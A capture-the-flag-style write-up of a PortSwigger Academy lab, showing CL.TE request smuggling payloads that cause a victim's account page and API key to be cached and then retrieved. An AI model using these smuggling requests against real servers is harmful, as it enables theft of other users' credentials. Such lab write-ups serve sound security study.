---
title: "Web Cache Deception via HTTP Request Smuggling | PortSwigger"
description: >-
  Web Cache Deception via HTTP Request Smuggling notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: arrow-right-arrow-left
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Web Cache Deception via HTTP Request Smuggling

### Exploiting HTTP Request Smuggling to Perform Web Cache Deception

{% embed URL="https://portswigger.net/web-security/request-smuggling/exploiting/lab-perform-web-cache-deception" %}

This lab features a front server and a background server. The front server does not support  chunked encoding  and caches some static resources.

The goal is to perform a  request smuggling  attack so that the next request sent by a victim causes the recording of its API key in the cache. Then you will have to recover this API key from the cache and submit it to validate the lab. /
It is necessary to wait **30 seconds** after accessing the lab before trying to trap the victim.

You can connect to your own account with: **wiener:peter**

#### **Notes**

* Even if the lab supports HTTP/2, the solution is based on techniques that can only be done in HTTP/1. It is possible to change the protocol in Burp Repeater from the  Request attributes  section of the Inspector.
* The lab simulates the activity of a victim user. All the few POST requests sent by the attacker, the victim will make his own. It is sometimes necessary to repeat the attack to synchronize the sequence correctly.

#### **Behavioral Analysis**

In the  My account  panel, you have your own API key.

<figure><img src="../../.gitbook/assets/{27ED4ED1-1CA7-4A7D-8E19-E44EB1411C8C}.png" alt=""><figcaption></figcaption></figure>

It is observed that the `tracking.js` file is cached for **30 seconds**.

<figure><img src="../../.gitbook/assets/{718A07ED-FD8B-40BF-88C3-D1DBF8044AE6}.png" alt=""><figcaption></figcaption></figure>

#### **Test Initial**

Sending the following incorrect request:

```http
POST / HTTP/1.1
Host: 0afb0023044a8040803d4efb00e3009b.web-security-academy.net
Content-Length: 35
Transfer-Encoding: chunked

0

GET /error HTTP/1.1
Test: A
```

We get a response **404**, which confirms usable behavior.

<figure><img src="../../.gitbook/assets/{ECE9AB42-5F91-41E3-9C65-F42C0F73B745}.png" alt=""><figcaption></figcaption></figure>

#### **Smuggling Targeted to /my-account**

A smuggled query for `/my-account` is then prepared:

```http
POST / HTTP/1.1
Host: 0afb0023044a8040803d4efb00e3009b.web-security-academy.net
Content-Length: 38
Transfer-Encoding: chunked

0

GET /my-account HTTP/1.1
Test: A
```

When the victim sends his own request after our injection, the response containing ** his API key** is stored in the cache instead of `tracking.js` file.

#### **Result**

When you load the cached resource, the administrator's API key will appear:

```
Your API Key is: WiH6ND6YwY5ISnCFYbKbTKFRwFF4VXnk
```

<figure><img src="../../.gitbook/assets/{C82E9E26-D383-4D26-B1A0-EF2A836FD52A}.png" alt=""><figcaption></figcaption></figure>
